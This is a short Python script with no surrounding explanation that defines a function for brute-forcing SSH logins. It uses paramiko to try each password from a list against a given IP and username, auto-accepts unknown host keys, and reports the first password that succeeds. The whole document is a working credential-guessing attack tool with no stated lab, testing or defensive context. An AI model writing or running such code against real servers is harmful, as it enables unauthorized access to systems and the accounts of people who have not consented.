import paramiko

def ssh_brute_force(ip, username, password_list):
    for password in password_list:
        try:
            ssh = paramiko.SSHClient()
            ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            ssh.connect(ip, username=username, password=password, timeout=3)
            print(f"✅ Password found: {password}")
            return True
        except:
            print(f"❌ Failed: {password}")
    return False
